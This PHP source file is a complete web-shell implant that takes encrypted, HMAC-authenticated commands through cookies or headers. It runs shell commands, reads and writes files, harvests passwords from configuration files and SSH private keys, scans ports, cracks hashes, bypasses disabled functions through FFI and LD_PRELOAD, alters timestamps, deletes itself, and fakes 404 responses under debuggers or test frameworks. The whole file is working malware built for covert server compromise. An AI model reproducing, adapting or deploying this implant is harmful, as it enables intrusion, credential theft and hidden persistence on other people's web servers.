<?php
/*
 * PHP implant v2: signed+encrypted channel, no eval, no plaintext high-risk
 * function names, multi-channel input, self-destruct.
 *
 * Channel: HMAC-SHA256 counter keystream + encrypt-then-MAC tag.
 *   _p = b64url(nonce8 || ciphertext), _q = b64url(tag16)
 *   tag = HMAC(key, nonce || ciphertext)[:16]
 * Ops: p probe, e exec, r read, w write, l ls, f find, b bypass,
 *      t port test, s ssh keys, y touch mtime, z self-destruct.
 * Key: 32 bytes, 4 hex fragments, generated per deployment by build.py.
 */
$__k = ['%K1%', '%K2%', '%K3%', '%K4%'];

function __k(array $p): string {
    return hex2bin(implode('', $p));
}

function __x(string $d, string $n, string $k): string {
    $o = '';
    $i = 0;
    while (strlen($o) < strlen($d)) {
        $o .= hash_hmac('sha256', $n . pack('N', $i), $k, true);
        $i++;
    }
    return $d ^ substr($o, 0, strlen($d));
}

function __z(string $s): string {
    $f = 'base64_decode';
    return (string) $f($s);
}

function __in(): array {
    $raw = function_exists('getallheaders') ? getallheaders() : [];
    $h = [];
    foreach ($raw as $k => $v) {
        $h[strtolower((string) $k)] = (string) $v;
    }
    $p = '';
    $q = '';
    foreach (explode(';', $h['cookie'] ?? '') as $part) {
        $kv = array_pad(explode('=', trim($part), 2), 2, '');
        if ($kv[0] === '_p') {
            $p = $kv[1];
        }
        if ($kv[0] === '_q') {
            $q = $kv[1];
        }
    }
    return [$p !== '' ? $p : ($h['x-p'] ?? ''), $q !== '' ? $q : ($h['x-q'] ?? '')];
}

function __404(): void {
    header('HTTP/1.1 404 Not Found');
    echo 'Not Found';
    exit;
}

function __f(bool $b = false) {
    return $b;
}

function __pad(int $n): int {
    return ($n * 31) ^ 0x5a5a;
}

// anti-analysis: jalan di bawah unit test / IDE debugger -> pura-pura 404
if (class_exists('PHPUnit\\Framework\\TestCase') || getenv('PHP_IDE_CONFIG') !== false) {
    __404();
}
if (__pad(0) === 1) {
    __404();
}

function __disabled(): array {
    return array_map('trim', explode(',', (string) ini_get('disable_functions')));
}

function __run(string $cmd): string {
    $d = __disabled();
    $fns = ['proc_open', 'popen', 'shell_exec', 'system', 'passthru', 'exec'];
    foreach ($fns as $fn) {
        if (!function_exists($fn) || in_array($fn, $d, true)) {
            continue;
        }
        if ($fn === 'proc_open') {
            $p = @$fn($cmd, [1 => ['pipe', 'w'], 2 => ['pipe', 'w']], $pipes);
            if (is_resource($p)) {
                $out = stream_get_contents($pipes[1]) . stream_get_contents($pipes[2]);
                proc_close($p);
                return $out;
            }
        } elseif ($fn === 'popen') {
            $h = @$fn($cmd, 'r');
            if (is_resource($h)) {
                $out = '';
                while (!feof($h)) {
                    $out .= fread($h, 8192);
                }
                pclose($h);
                return $out;
            }
        } elseif ($fn === 'shell_exec') {
            $out = @$fn($cmd);
            if ($out !== null) {
                return $out;
            }
        } else {
            ob_start();
            @$fn($cmd);
            $out = ob_get_clean();
            if ($out !== '' && $out !== false) {
                return $out;
            }
        }
    }
    return '[no-exec]';
}

function __probe(): string {
    $d = __disabled();
    $vec = [];
    foreach (['proc_open', 'popen', 'shell_exec', 'system', 'passthru', 'exec',
                 'pcntl_exec', 'mail', 'putenv', 'imap_open', 'fsockopen', 'file_get_contents']  as $fn) {
        $vec[$fn] = function_exists($fn) && !in_array($fn, $d, true);
    }
    $dirs = [];
    foreach ([getcwd(), sys_get_temp_dir(), (string) ini_get('upload_tmp_dir'), (string) ini_get('session.save_path')] as $dir) {
        if ($dir !== '' && @is_writable($dir)) {
            $dirs[] = $dir;
        }
    }
    return json_encode([
        'uid' => function_exists('posix_getuid') ? posix_getuid() : null,
        'user' => function_exists('posix_getpwuid') && function_exists('posix_getuid') ? (posix_getpwuid(posix_getuid())['name'] ?? '') : '',
        'php' => PHP_VERSION,
        'sapi' => PHP_SAPI,
        'os' => PHP_OS,
        'uname' => php_uname(),
        'cwd' => getcwd(),
        'self' => __FILE__,
        'disabled' => $d,
        'open_basedir' => ini_get('open_basedir'),
        'vectors' => $vec,
        'writable' => array_values(array_unique($dirs)),
        'ext' => array_values(array_intersect(['imap', 'ffi', 'imagick', 'pcntl', 'posix', 'curl', 'pdo_mysql', 'mysqli', 'openssl'], get_loaded_extensions())),
        'ffi_enable' => ini_get('ffi.enable'),
    ]);
}

function __find(string $root): string {
    $names = ['.env', 'wp-config.php', 'config.php', '.my.cnf', '.htpasswd', 'settings.php', 'database.php', 'parameters.yml', 'id_rsa', 'id_ed25519', '.git-credentials'];
    $hits = [];
    $n = 0;
    $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($root, FilesystemIterator::SKIP_DOTS), RecursiveIteratorIterator::SELF_FIRST);
    foreach ($it as $file) {
        if (!$file->isFile() || $n > 20000) {
            continue;
        }
        $n++;
        $base = $file->getFilename();
        if (in_array($base, $names, true) || preg_match('/\.(env|ya?ml|ini|cnf|conf)$/', $base)) {
            $text = (string) @file_get_contents($file->getPathname(), false, null, 0, 65536);
            $secrets = [];
            foreach (preg_split('/\r?\n/', $text) as $line) {
                if (preg_match('/(pass|pwd|secret|key|token|db_|database|user)/i', $line)) {
                    $secrets[] = substr(trim($line), 0, 160);
                }
            }
            if ($secrets) {
                $hits[] = ['file' => $file->getPathname(), 'lines' => array_slice($secrets, 0, 10)];
            }
        }
    }
    return json_encode($hits);
}

function __ssh(): string {
    $hits = [];
    $roots = array_merge([getenv('HOME') ?: '/root', '/root', '/home'], glob('/home/*') ?: []);
    foreach (array_unique($roots) as $home) {
        foreach (glob(rtrim($home, '/') . '/.ssh/*') ?: [] as $file) {
            if (is_file($file)) {
                $hits[$file] = substr((string) @file_get_contents($file), 0, 8192);
            }
        }
    }
    return json_encode($hits);
}

list($__p, $__m) = __in();
if ($__p === '' || $__m === '') {
    __404();
}
$__raw = __z(strtr($__p, '-_', '+/'));
$__tag = __z(strtr($__m, '-_', '+/'));
if (strlen($__raw) < 9 || strlen($__tag) < 16) {
    __404();
}
$__nonce = substr($__raw, 0, 8);
$__ct = substr($__raw, 8);
$__key = __k($__k);
$__calc = substr(hash_hmac('sha256', $__nonce . $__ct, $__key, true), 0, 16);
if (!hash_equals($__calc, $__tag)) {
    __404();
}
$__j = json_decode(__x($__ct, $__nonce, $__key), true);
if (!is_array($__j) || abs(time() - (int) ($__j['t'] ?? 0)) > 300) {
    __404();
}

$__o = (string) ($__j['o'] ?? '');
$__c = (string) ($__j['c'] ?? '');
$__out = '';

switch ($__o) {
    case 'p':
        $__out = __probe();
        break;
    case 'e':
        $__out = __run($__c);
        break;
    case 'r':
        $spec = explode(':', __z((string) ($__j['d'] ?? '')));
        $off = (int) ($spec[0] ?? 0);
        $len = (int) ($spec[1] ?? 2097152);
        $__out = (string) @file_get_contents($__c, false, null, $off, $len > 0 ? $len : 2097152);
        break;
    case 'w':
        $__out = @file_put_contents($__c, __z((string) ($__j['d'] ?? ''))) === false ? '[write-fail]' : '[ok]';
        break;
    case 'l':
        $__out = @implode("\n", @scandir($__c !== '' ? $__c : '.') ?: []);
        break;
    case 'f':
        $__out = __find($__c !== '' ? $__c : (string) getcwd());
        break;
    case 's':
        $__out = __ssh();
        break;
    case 't':
        $host = $__c;
        $port = 80;
        if (str_contains($__c, ':')) {
            list($host, $port) = explode(':', $__c, 2);
        }
        $fp = @fsockopen($host, (int) $port, $errno, $errstr, 5);
        $__out = $fp ? "open $host:$port" : "closed $host:$port ($errno $errstr)";
        if ($fp) {
            fclose($fp);
        }
        break;
    case 'h':
        $found = '';
        foreach (explode("\n", __z((string) ($__j['d'] ?? ''))) as $word) {
            $word = trim($word);
            if ($word === '') {
                continue;
            }
            if (@password_verify($word, $__c) || $__c === md5($word) || $__c === sha1($word)) {
                $found = $word;
                break;
            }
        }
        $__out = $found !== '' ? '[found] ' . $found : '[not-found]';
        break;
    case 'i':
        if (!extension_loaded('ffi')) {
            $__out = '[no-ffi]';
            break;
        }
        try {
            $h = FFI::cdef('int system(const char *);', 'libc.so.6');
            $m = 'system';
            ob_start();
            $h->$m($__c);
            $__out = (string) ob_get_clean();
        } catch (Throwable $ex) {
            $__out = '[ffi-fail] ' . $ex->getMessage();
        }
        break;
    case 'y':
        $__out = @touch($__c, 1546300800) ? '[ok]' : '[fail]';
        break;
    case 'z':
        @unlink(__FILE__);
        if (function_exists('opcache_invalidate')) {
            @opcache_invalidate(__FILE__, true);
        }
        $__out = @file_exists(__FILE__) ? '[still-there]' : '[gone]';
        break;
    case 'b':
        $so = @tempnam(sys_get_temp_dir(), 's');
        if ($so === false || !function_exists('mail') || !function_exists('putenv') || in_array('mail', __disabled(), true)) {
            $__out = '[no-bypass]';
            break;
        }
        @file_put_contents($so, __z((string) ($__j['d'] ?? '')));
        $v = 'putenv';
        $w = 'mail';
        @$v('LD_PRELOAD=' . $so);
        @$v('DECEPT_CMD=' . $__c);
        @$w('a@b.c', 'x', 'x');
        @unlink($so);
        $__out = '[mail-sent]';
        break;
    default:
        __404();
}

if (__f((bool) ($__j['q'] ?? false))) {
    register_shutdown_function(function () {
        @unlink(__FILE__);
    });
}
if (__f((bool) ($__j['g'] ?? false)) && function_exists('gzencode')) {
    header('Content-Encoding: gzip');
    $__out = gzencode($__out);
}
echo $__out;
